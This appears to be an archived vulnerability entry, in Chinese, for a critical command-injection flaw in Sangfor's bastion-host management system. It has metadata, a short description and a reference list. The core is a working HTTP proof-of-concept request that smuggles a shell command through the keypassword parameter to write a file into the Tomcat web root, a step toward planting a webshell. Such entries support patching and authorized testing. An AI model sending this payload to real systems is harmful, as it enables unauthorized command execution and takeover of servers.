---
title: 深信服运维安全管理系统 protocol_session 远程代码执行漏洞
cve: ''
severity: 严重
type: 命令注入
vendor: 深信服
product: 深信服运维安全管理系统
published: '2025-11-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10301.html
biupoc_url: https://poc.biu.life/ti/AddGDp666enRkRcTtRvJX1TN6PG-nZD4Zj0iVInuNfY1qLo_bNlk-WEbCBnib5EeHN1pOcQEkDABniMIT2UNRjn2-Kj1FvwwY_7yftBbB4qRq6Wo3o7513MBlLQWkM6jB-S7lvan
references:
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://www.sentinelone.com/vulnerability-database/cve-2025-15502/
- https://github.com/master-abc/cve/issues/14
- https://cve.imfht.com/detail/CVE-2025-15502?lang=en
- https://www.sentinelone.com/vulnerability-database/cve-2026-1324/
- https://www.thehackerwire.com/sangfor-om-rce-via-command-injection/
- https://blog.csdn.net/murphysec/article/details/149082475
- https://zhuanlan.zhihu.com/p/16431373845
---

# 深信服运维安全管理系统 protocol_session 远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AddGDp666enRkRcTtRvJX1TN6PG-nZD4Zj0iVInuNfY1qLo_bNlk-WEbCBnib5EeHN1pOcQEkDABniMIT2UNRjn2-Kj1FvwwY_7yftBbB4qRq6Wo3o7513MBlLQWkM6jB-S7lvan) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令注入
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2025-11-03
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统接口protocol_session未对传入的参数进行校验，导致在堡垒机设备服务器执行任意命令，可写入webshell获取服务器远程控制权限。

## PoC

```http
GET /isomp-protocol/protocol/session?keyPath=/etc/passwd&protocol=ssh&keypassword=123456%27%3Becho+fd827c76d2+%3E%20/usr/local/tomcat/webapps/fort/trust/version/randomstr.txt;&sshd=1 HTTP/1.1
```

独立文件：[`pocs/2025/2025_深信服运维安全管理系统-protocol-session-远程代码执行漏洞.http`](../../pocs/2025/2025_深信服运维安全管理系统-protocol-session-远程代码执行漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10301.html
- https://www.sangfor.com.cn/sec_center/details/5802e177c6a84e1eb7389809936a13fc
- https://www.sentinelone.com/vulnerability-database/cve-2025-15502/
- https://github.com/master-abc/cve/issues/14
- https://cve.imfht.com/detail/CVE-2025-15502?lang=en
- https://www.sentinelone.com/vulnerability-database/cve-2026-1324/
- https://www.thehackerwire.com/sangfor-om-rce-via-command-injection/
- https://blog.csdn.net/murphysec/article/details/149082475
- https://zhuanlan.zhihu.com/p/16431373845
